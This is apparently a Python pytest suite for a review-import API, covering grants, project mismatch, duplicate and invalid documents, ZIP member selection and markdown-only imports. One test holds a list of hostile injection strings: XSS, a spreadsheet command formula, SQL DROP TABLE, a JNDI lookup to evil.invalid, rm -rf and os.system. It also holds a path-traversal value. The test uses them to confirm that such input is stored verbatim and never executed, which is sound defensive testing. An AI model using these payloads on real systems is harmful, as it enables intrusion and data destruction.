"""Review import API: grants, linkage, project mismatch, duplicates, rejection of bad documents,
untrusted content kept verbatim, ZIP member selection, markdown-only imports, raw content."""

from __future__ import annotations

import hashlib
import io
import json
import zipfile
from pathlib import Path

import pytest

from app.storage import review_loop
from app.storage.db import connect

from .test_xray_api import P, _activity, _project

REPO = Path(__file__).resolve().parents[2]
SPEC_PART9 = REPO / "shared" / "schemas" / "wrp" / "1.0" / "examples" / "spec_part9_response.json"


# ---------------------------------------------------------------- helpers
def grant(client, path: Path) -> str:
    r = client.post("/api/v1/files/grants", json={"path": str(path)})
    assert r.status_code == 201, r.text
    return r.json()["grant_id"]


def do_import(client, pid: str, path: Path, **kw):
    return client.post(f"{P}/{pid}/reviews/imports", json={"grant_id": grant(client, path), **kw})


def response_doc(pid: str = "PROJECT-X", review_id: str = "REV-EXTERNAL-1", findings=None, **extra) -> dict:
    doc = {"protocol": "WRP", "protocol_version": "1.0", "document_type": "review_response",
           "review_id": review_id, "project_id": pid, "reviewer": {"provider": "Claude"},
           "findings": findings if findings is not None else [
               {"finding_id": "F001", "claim": "Something is off", "category": "risk", "severity": "high"}]}
    doc.update(extra)
    return doc


def write_json(path: Path, doc) -> Path:
    path.write_text(json.dumps(doc, ensure_ascii=False, indent=1), encoding="utf-8")
    return path


def _db(services, pid: str):
    return connect(services.layout.project_db(pid))


def code_of(r) -> str:
    return r.json()["error"]["code"]


# ---------------------------------------------------------------- spec Part 9 example
def test_import_spec_part9_example_mismatch_then_accepted(client, services):
    pid = _project(client, "Part 9")["id"]
    r = do_import(client, pid, SPEC_PART9)
    assert r.status_code == 409 and code_of(r) == "project_mismatch"
    assert r.json()["error"]["details"] == {"document_project_id": "PROJECT-001", "review_id": "REV-001"}
    # nothing was persisted by the rejected attempt
    assert client.get(f"{P}/{pid}/reviews/imports").json() == []
    assert not (services.layout.project_dir(pid) / "reviews" / "imports").exists()

    r = do_import(client, pid, SPEC_PART9, accept_project_mismatch=True)
    assert r.status_code == 201, r.text
    imp = r.json()
    assert imp["import_id"].startswith("imp_") and imp["review_id"] == "REV-001"
    assert imp["kind"] == "structured" and imp["finding_count"] == 1 and imp["rejected_findings"] == []
    assert imp["linked_export"] is False and imp["linked_export_id"] is None
    assert imp["project_mismatch_accepted"] is True and imp["round"] == 1
    assert imp["reviewer_provider"] == "Claude" and imp["protocol_version"] == "1.0"
    assert imp["raw_sha256"] == hashlib.sha256(SPEC_PART9.read_bytes()).hexdigest()
    assert imp["raw_file_name"] == "spec_part9_response.json"
    assert any("unknown file 'schedule.xlsx'" in w for w in imp["warnings"])

    findings = client.get(f"{P}/{pid}/reviews/findings").json()
    assert len(findings) == 1
    f = findings[0]
    assert f["current_status"] == "PENDING" and f["latest_verification_id"] is None  # import never verifies
    assert f["finding_id"] == "F001" and f["origin"] == "external" and f["round"] == 1
    assert f["suggested_method"] == "formula_pattern_comparison"
    assert f["claim"] == "The formula differs from comparable weekly formulas."
    assert f["raw"] == json.loads(SPEC_PART9.read_text(encoding="utf-8"))["findings"][0]
    with _db(services, pid) as conn:
        assert conn.execute("SELECT COUNT(*) FROM verification_records").fetchone()[0] == 0

    events = [e for e in _activity(client, pid) if e["action"] == "review.imported"]
    assert len(events) == 1 and events[0]["target"] == imp["import_id"]
    d = events[0]["details"]
    assert d["mismatch_accepted"] is True and d["linked"] is False and d["finding_count"] == 1
    assert d["rejected_count"] == 0 and d["provider"] == "Claude" and d["review_id"] == "REV-001"
    assert d["warnings"] == len(imp["warnings"])

    # stored original, server-chosen name
    stored = services.layout.project_dir(pid) / "reviews" / "imports" / imp["import_id"] / "original.json"
    assert stored.read_bytes() == SPEC_PART9.read_bytes()

    # duplicate
    r = do_import(client, pid, SPEC_PART9, accept_project_mismatch=True)
    assert r.status_code == 409 and code_of(r) == "already_imported"
    assert r.json()["error"]["details"] == {"import_id": imp["import_id"]}

    # detail, list, raw
    detail = client.get(f"{P}/{pid}/reviews/imports/{imp['import_id']}").json()
    assert detail == imp
    listed = client.get(f"{P}/{pid}/reviews/imports").json()
    assert [i["import_id"] for i in listed] == [imp["import_id"]] and "markdown_text" not in listed[0]
    raw = client.get(f"{P}/{pid}/reviews/imports/{imp['import_id']}/raw").json()
    assert raw == {"media_type": "application/json", "text": SPEC_PART9.read_bytes().decode("utf-8"),
                   "size_bytes": SPEC_PART9.stat().st_size, "sha256": imp["raw_sha256"]}


# ---------------------------------------------------------------- transport / validation errors
def test_unsupported_file_and_payload_too_large(client, tmp_path, monkeypatch):
    pid = _project(client)["id"]
    csv = tmp_path / "review.csv"
    csv.write_text("a,b\n1,2\n", encoding="utf-8")
    r = do_import(client, pid, csv)
    assert r.status_code == 422 and code_of(r) == "unsupported_review_file"

    path = write_json(tmp_path / "big.json", response_doc(summary="x" * 500))
    monkeypatch.setattr(review_loop, "MAX_TEXT_REVIEW_BYTES", 200)
    r = do_import(client, pid, path)
    assert r.status_code == 422 and code_of(r) == "payload_too_large"
    assert r.json()["error"]["details"] == {"max_bytes": 200}
    monkeypatch.setattr(review_loop, "MAX_ZIP_REVIEW_BYTES", 100)
    zpath = tmp_path / "big.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("response.json", json.dumps(response_doc(summary="y" * 2000)))
    r = do_import(client, pid, zpath)
    assert r.status_code == 422 and code_of(r) == "payload_too_large"
    monkeypatch.undo()
    assert do_import(client, pid, path).status_code == 409  # mismatch, so the size check passed
    r = client.post(f"{P}/{pid}/reviews/imports", json={"grant_id": "grt_" + "0" * 32})
    assert r.status_code == 404
    assert client.get(f"{P}/{pid}/reviews/imports").json() == []


def test_invalid_documents_are_rejected(client, tmp_path):
    pid = _project(client)["id"]
    bad = tmp_path / "bad.json"
    bad.write_text('{"protocol": "WRP", ', encoding="utf-8")
    r = do_import(client, pid, bad)
    assert r.status_code == 422 and code_of(r) == "invalid_json"

    r = do_import(client, pid, write_json(tmp_path / "v9.json", response_doc(pid, protocol_version="9.0")))
    assert r.status_code == 422 and code_of(r) == "unsupported_version"

    doc = response_doc(pid)
    del doc["reviewer"]
    r = do_import(client, pid, write_json(tmp_path / "noreviewer.json", doc))
    assert r.status_code == 422 and code_of(r) == "schema_invalid"
    assert client.get(f"{P}/{pid}/reviews/imports").json() == []


def test_duplicate_ids_and_partially_valid_document(client, tmp_path):
    pid = _project(client)["id"]
    findings = [
        {"finding_id": "F001", "claim": "first"},
        {"finding_id": "F001", "claim": "duplicate id"},
        {"finding_id": "F002", "claim": "valid", "severity": "HIGH"},
        {"finding_id": "F003"},  # claim missing
        "not an object",
        {"finding_id": "F004", "claim": "valid too", "x_extra": {"kept": True}},
    ]
    r = do_import(client, pid, write_json(tmp_path / "partial.json", response_doc(pid, findings=findings)))
    assert r.status_code == 201, r.text
    imp = r.json()
    assert imp["finding_count"] == 2
    rejected = {(x["index"], x["finding_id"]) for x in imp["rejected_findings"]}
    assert rejected == {(0, "F001"), (1, "F001"), (3, "F003"), (4, None)}
    assert any("duplicate finding_id" in e for x in imp["rejected_findings"] if x["index"] == 0 for e in x["errors"])
    assert any("Duplicate finding_id 'F001'" in w for w in imp["warnings"])
    found = {f["finding_id"]: f for f in client.get(f"{P}/{pid}/reviews/findings").json()}
    assert set(found) == {"F002", "F004"}
    assert found["F002"]["severity"] == "high" and found["F002"]["raw"]["severity"] == "HIGH"  # original kept
    assert found["F004"]["raw"]["x_extra"] == {"kept": True}


MALICIOUS = [
    "<script>alert('x')</script><img src=x onerror=alert(1)>",
    "=cmd|' /C calc'!A0",
    "'; DROP TABLE review_findings; --",
    "{{7*7}} ${jndi:ldap://evil.invalid/a} $(rm -rf /) `id`",
    "__import__('os').system('echo pwned')",
    "‮evil\u0000-free text with unicode åäö \U0001F600",
]


def test_malicious_strings_are_preserved_verbatim_and_never_executed(client, services, tmp_path):
    pid = _project(client)["id"]
    findings = [{"finding_id": f"F{i:03d}", "claim": text.replace("\u0000", ""), "category": text[:60],
                 "reasoning": text, "evidence": [text, {"description": text, "value": text}],
                 "location": {"file": "../../../../etc/passwd", "sheet": text[:200], "cell": "A1"},
                 "suggested_verification": {"method": "os.system", "parameters": {"cmd": text}}}
                for i, text in enumerate(MALICIOUS, 1)]
    path = write_json(tmp_path / "evil.json", response_doc(pid, findings=findings, summary=MALICIOUS[0],
                                                           markdown_report="# Report\n" + MALICIOUS[0]))
    r = do_import(client, pid, path)
    assert r.status_code == 201, r.text
    imp = r.json()
    assert imp["finding_count"] == len(MALICIOUS)
    assert imp["markdown_text"] == "# Report\n" + MALICIOUS[0]
    got = {f["finding_id"]: f for f in client.get(f"{P}/{pid}/reviews/findings").json()}
    for f in findings:
        assert got[f["finding_id"]]["raw"] == f
        assert got[f["finding_id"]]["claim"] == f["claim"]
    # verification of an unknown method never runs anything
    key = got["F005"]["id"]
    from .test_xray_api import _poll
    job = _poll(client, client.post(f"{P}/{pid}/reviews/findings/{key}/verify", json={}).json()["id"])
    assert job["status"] == "succeeded", job
    assert job["result"]["status"] == "NOT_VERIFIABLE"
    with _db(services, pid) as conn:
        assert conn.execute("SELECT COUNT(*) FROM review_findings").fetchone()[0] == len(MALICIOUS)
    assert not (tmp_path / "pwned").exists()
    assert client.get(f"{P}/{pid}/reviews/imports/{imp['import_id']}/raw").json()["text"] == \
        path.read_bytes().decode("utf-8")


# ---------------------------------------------------------------- zip / markdown / raw
def test_zip_with_package_members_picks_the_real_response(client, tmp_path):
    pid = _project(client)["id"]
    real = response_doc(pid, findings=[{"finding_id": "R001", "claim": "real finding"}])
    example = response_doc(pid, findings=[{"finding_id": "EX1", "claim": "example"}], x_workforge_example=True)
    zpath = tmp_path / "reply.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("review_package.json", json.dumps(response_doc(pid, findings=[
            {"finding_id": "PKG", "claim": "package member"}])))
        zf.writestr("schemas/review_response.example.json", json.dumps(example))
        zf.writestr("my_response.json", json.dumps(real))
        zf.writestr("notes.md", "Reviewer notes")
    r = do_import(client, pid, zpath)
    assert r.status_code == 201, r.text
    imp = r.json()
    assert imp["finding_count"] == 1
    members = {m["member"] for m in imp["ignored_members"]}
    assert {"review_package.json", "schemas/review_response.example.json"} <= members
    assert [f["finding_id"] for f in client.get(f"{P}/{pid}/reviews/findings").json()] == ["R001"]
    assert imp["markdown_text"] == "Reviewer notes" and imp["has_markdown_report"] is True
    raw = client.get(f"{P}/{pid}/reviews/imports/{imp['import_id']}/raw").json()
    assert raw["media_type"] == "application/zip" and raw["text"] is None
    assert raw["size_bytes"] == zpath.stat().st_size
    assert raw["sha256"] == hashlib.sha256(zpath.read_bytes()).hexdigest()

    only_example = tmp_path / "example.zip"
    with zipfile.ZipFile(only_example, "w") as zf:
        zf.writestr("schemas/review_response.example.json", json.dumps(example))
        zf.writestr("example.json", json.dumps(example))
    r = do_import(client, pid, only_example)
    assert r.status_code == 422 and code_of(r) == "example_document_not_a_review"


def test_markdown_only_requires_review_link(client, tmp_path):
    pid = _project(client)["id"]
    text = "# Review notes\r\n\r\nG24 looks *odd*.  <b>not html</b>\nåäö \U0001F600\n"
    md = tmp_path / "notes.md"
    md.write_bytes(text.encode("utf-8"))
    r = do_import(client, pid, md)
    assert r.status_code == 422 and code_of(r) == "review_link_required"
    r = do_import(client, pid, md, attach_to_review_id="REV-NOPE")
    assert r.status_code == 422 and code_of(r) == "review_link_required"

    base = do_import(client, pid, write_json(tmp_path / "base.json", response_doc(pid, review_id="REV-EXT-7")))
    assert base.status_code == 201, base.text
    r = do_import(client, pid, md, attach_to_review_id="REV-EXT-7")
    assert r.status_code == 201, r.text
    imp = r.json()
    assert imp["kind"] == "markdown_only" and imp["finding_count"] == 0 and imp["review_id"] == "REV-EXT-7"
    assert imp["round"] == base.json()["round"] and imp["has_markdown_report"] is True
    assert imp["markdown_text"] == text and imp["reviewer_provider"] == "unknown"
    raw = client.get(f"{P}/{pid}/reviews/imports/{imp['import_id']}/raw").json()
    assert raw["text"] == text and raw["media_type"].startswith("text/markdown")
    assert client.get(f"{P}/{pid}/reviews/findings", params={"import_id": imp["import_id"]}).json() == []


def test_unknown_ids_are_404(client):
    pid = _project(client)["id"]
    for url in (f"{P}/{pid}/reviews/imports/imp_0000000000000000", f"{P}/{pid}/reviews/imports/../x",
                f"{P}/{pid}/reviews/imports/imp_0000000000000000/raw",
                f"{P}/{pid}/reviews/findings/fnd_0000000000000000"):
        assert client.get(url).status_code == 404, url
    r = client.post(f"{P}/{pid}/reviews/findings/fnd_0000000000000000/verify", json={})
    assert r.status_code == 404 and code_of(r) == "finding_not_found"
    r = client.post(f"{P}/{pid}/reviews/imports/imp_0000000000000000/verify-all", json={})
    assert r.status_code == 404 and code_of(r) == "import_not_found"
    r = client.post(f"{P}/{pid}/reviews/findings/fnd_0000000000000000/decisions", json={"decision": "accept"})
    assert r.status_code == 404
    assert client.get(f"{P}/prj_0000000000000000/reviews/imports").status_code == 404


@pytest.mark.parametrize("ext", ["json", "md"])
def test_imports_of_text_files_store_exact_bytes(client, services, tmp_path, ext):
    pid = _project(client)["id"]
    if ext == "json":
        path = write_json(tmp_path / "r.json", response_doc(pid))
        r = do_import(client, pid, path)
    else:
        do_import(client, pid, write_json(tmp_path / "r.json", response_doc(pid, review_id="REV-A")))
        path = tmp_path / "r.md"
        path.write_text("plain notes", encoding="utf-8")
        r = do_import(client, pid, path, attach_to_review_id="REV-A")
    assert r.status_code == 201, r.text
    iid = r.json()["import_id"]
    stored = services.layout.project_dir(pid) / "reviews" / "imports" / iid / f"original.{ext}"
    assert stored.read_bytes() == path.read_bytes()
    assert not list(stored.parent.glob("*.partial"))
